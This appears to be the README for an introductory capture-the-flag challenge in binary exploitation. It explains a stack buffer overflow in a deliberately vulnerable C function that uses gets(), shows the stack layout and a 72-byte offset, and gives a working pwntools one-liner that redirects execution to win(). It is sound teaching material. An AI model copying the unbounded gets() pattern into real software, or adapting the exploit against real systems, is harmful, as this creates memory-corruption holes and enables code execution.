# Challenge 01 — Classic Buffer Overflow

**Difficulty:** ⭐ Easy  
**Category:** Binary Exploitation  
**Technique:** Stack Buffer Overflow → RIP Overwrite

---

## Description

A classic introductory challenge. The program calls `gets()` which reads an unlimited amount of data into a fixed-size stack buffer — giving you direct control over the return address.

---

## Binary Properties

```
Arch:   x86-64
RELRO:  Partial
Canary: No
NX:     No
PIE:    No
```

---

## Vulnerability

```c
void vuln() {
    char buf[64];
    gets(buf);   // ← gets() has no length limit!
}
```

`gets()` reads input until a newline with zero bounds checking. Writing more than 64 bytes overflows into the saved base pointer (RBP) and then the saved return address (RIP).

---

## Memory Layout (Stack Frame of `vuln`)

```
High address
┌─────────────────────┐
│  return address (8) │ ← overwrite this with win()
├─────────────────────┤
│  saved RBP      (8) │ ← garbage
├─────────────────────┤
│  buf[64]            │ ← starts here, fill with 'A' × 64
└─────────────────────┘
Low address
```

Total padding before RIP = 64 + 8 = **72 bytes**

---

## Exploit Steps

1. **Find offset** — use cyclic pattern or manual calculation
2. **Find win()** — `objdump -d vuln | grep win` or `readelf -s vuln`
3. **Craft payload** — `b'A' * 72 + p64(win_addr)`
4. **Send** — via pwntools or `python3 -c "..." | ./vuln`

---

## Solution

```bash
make          # Build binary
make solve    # Run exploit
```

Or manually:

```bash
python3 -c "
from pwn import *
elf = ELF('./vuln')
payload = b'A' * 72 + p64(elf.sym['win'])
sys.stdout.buffer.write(payload + b'\n')
" | ./vuln
```

---

## Key Concepts

- **Stack layout** — local variables, saved RBP, return address
- **`gets()` unsafety** — never use `gets()` in production code
- **RIP control** — overwriting the return address redirects execution

---

## Further Reading

- [Stack Smashing Explained](https://inst.eecs.berkeley.edu/~cs161/fa08/papers/stack_smashing.pdf)
- [pwn.college — Intro to Pwning](https://pwn.college/)
- [LiveOverflow — Binary Exploitation Playlist](https://www.youtube.com/playlist?list=PLhixgUqwRTjxglIswKp9mpkfPNfHkzyeN)
